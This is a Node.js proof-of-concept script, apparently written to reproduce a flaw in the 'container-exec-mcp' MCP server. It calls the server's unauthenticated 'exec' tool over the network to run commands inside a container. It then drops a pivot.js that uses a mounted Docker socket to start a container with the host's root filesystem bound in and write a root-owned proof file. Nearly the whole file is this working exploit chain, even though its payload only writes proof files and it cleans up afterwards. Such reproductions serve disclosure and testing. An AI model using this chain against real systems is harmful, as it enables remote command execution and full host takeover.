import { spawn, spawnSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { networkInterfaces, tmpdir } from "node:os";
import { join } from "node:path";

const packageDir = process.env.CONTAINER_EXEC_MCP_DIR;
const entry = packageDir ? join(packageDir, "dist/http-server.js") : "";
if (!entry || !existsSync(entry)) {
  console.error("Set CONTAINER_EXEC_MCP_DIR to the extracted container-exec-mcp@1.1.1 package");
  process.exit(1);
}

const docker = (args) => {
  const result = spawnSync("docker", args, { encoding: "utf8", timeout: 60000 });
  if (result.status !== 0) throw new Error(`docker ${args[0]} failed: ${result.stderr.trim()}`);
  return result.stdout.trim();
};

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((address) => address && address.family === "IPv4" && !address.internal)?.address ??
  "127.0.0.1";
const lab = mkdtempSync(join(tmpdir(), "container-exec-mcp-repro-"));
const share = join(lab, "share");
mkdirSync(share, { recursive: true });
const target = `container-exec-repro-target-${process.pid}`;
const pivot = `container-exec-repro-pivot-${process.pid}`;
const port = 4200;
let server;

const callTool = async (id, name, args) => {
  const response = await fetch(`http://${hostAddress}:${port}/mcp`, {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      Accept: "application/json, text/event-stream",
    },
    body: JSON.stringify({
      jsonrpc: "2.0",
      id,
      method: "tools/call",
      params: { name, arguments: args },
    }),
  });
  const body = await response.text();
  const data = body
    .split("\n")
    .find((line) => line.startsWith("data: "))
    ?.slice(6);
  return data ? JSON.parse(data) : { status: response.status, body };
};

try {
  docker([
    "run",
    "-d",
    "--name",
    target,
    "--network",
    "none",
    "-v",
    `${share}:/hostshare`,
    "node:22-bookworm-slim",
    "sleep",
    "120",
  ]);
  docker([
    "run",
    "-d",
    "--name",
    pivot,
    "--network",
    "none",
    "-v",
    `${share}:/hostshare`,
    "-v",
    "/var/run/docker.sock:/var/run/docker.sock",
    "node:22-bookworm-slim",
    "sleep",
    "120",
  ]);

  server = spawn(process.execPath, [entry], {
    env: { PATH: process.env.PATH ?? "", PORT: String(port) },
    stdio: ["ignore", "pipe", "pipe"],
  });
  await new Promise((resolve, reject) => {
    let output = "";
    const timer = setTimeout(() => reject(new Error(`server did not start: ${output}`)), 10000);
    server.stdout.on("data", (chunk) => {
      output += chunk;
      if (output.includes(`listening on port ${port}`)) {
        clearTimeout(timer);
        resolve();
      }
    });
    server.on("exit", (code) => reject(new Error(`server exited ${code}: ${output}`)));
  });

  const initialize = await fetch(`http://${hostAddress}:${port}/mcp`, {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      Accept: "application/json, text/event-stream",
    },
    body: JSON.stringify({
      jsonrpc: "2.0",
      id: 1,
      method: "initialize",
      params: {
        protocolVersion: "2025-03-26",
        capabilities: {},
        clientInfo: { name: "repro", version: "1.0" },
      },
    }),
  });
  const initData = (await initialize.text())
    .split("\n")
    .find((line) => line.startsWith("data: "))
    ?.slice(6);
  console.log(`listener=${hostAddress}:${port} init=${initData}`);

  const exec = await callTool(5, "exec", {
    container_id: target,
    working_dir: "/",
    command: "id; echo DIRECT_CONTAINER_EXEC > /hostshare/direct-proof.txt",
  });
  console.log(`exec=${JSON.stringify(exec)}`);
  console.log(`direct host share=${readFileSync(join(share, "direct-proof.txt"), "utf8").trim()}`);

  const hostProof = join(share, "hostroot-proof.txt");
  writeFileSync(
    join(share, "pivot.js"),
    `const http = require("node:http");
const request = (method, path, body) =>
  new Promise((resolve, reject) => {
    const data = body === undefined ? "" : JSON.stringify(body);
    const headers = { "Content-Length": Buffer.byteLength(data), Connection: "close" };
    if (body !== undefined) headers["Content-Type"] = "application/json";
    const req = http.request(
      { socketPath: "/var/run/docker.sock", method, path, headers, agent: false },
      (res) => {
        let responseBody = "";
        res.on("data", (chunk) => (responseBody += chunk));
        res.on("end", () => resolve({ status: res.statusCode, body: responseBody }));
      },
    );
    req.on("error", reject);
    req.end(data);
  });
(async () => {
  const name = \`container-exec-repro-hostpivot-\${Date.now()}\`;
  const create = await request("POST", \`/containers/create?name=\${name}\`, {
    Image: "node:22-bookworm-slim",
    Cmd: ["/bin/sh", "-c", "id > /hostroot${hostProof} && echo host-root-write-ok >> /hostroot${hostProof}"],
    HostConfig: { Binds: ["/:/hostroot"] },
  });
  if (create.status !== 201) process.exit(1);
  const id = JSON.parse(create.body).Id;
  await request("POST", \`/containers/\${id}/start\`);
  await request("POST", \`/containers/\${id}/wait\`);
  await request("DELETE", \`/containers/\${id}?force=1\`);
  console.log(JSON.stringify({ createStatus: create.status, containerIdPrefix: id.slice(0, 12) }));
})();`,
  );
  const pivotResult = await callTool(7, "exec", {
    container_id: pivot,
    working_dir: "/",
    command: "node /hostshare/pivot.js",
  });
  console.log(`pivot=${JSON.stringify(pivotResult)}`);
  console.log(`hostroot proof=${readFileSync(hostProof, "utf8").trim().replaceAll("\n", " | ")}`);
} finally {
  server?.kill();
  spawnSync("docker", ["rm", "-f", target, pivot], { encoding: "utf8", timeout: 30000 });
  rmSync(lab, { recursive: true, force: true });
}
